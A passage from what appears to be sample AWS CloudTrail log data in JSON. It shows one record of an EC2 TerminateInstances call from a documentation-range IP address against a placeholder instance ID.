    "id": "ct-22",
    "eventTime": "2025-03-11T03:38:12Z",
    "eventSource": "ec2.amazonaws.com",
    "eventName": "TerminateInstances",
    "sourceIPAddress": "203.0.113.118",
    "requestParameters": { "instancesSet": { "items": [{ "instanceId": "i-0b1llingexample" }] } },
    "responseElements": { "instancesSet": { "items": [{ "instanceId": "i-0b1llingexample", "previousState": { "name": "running" }, "currentState": { "name": "shutting-down" } }] } }
  }
]
```
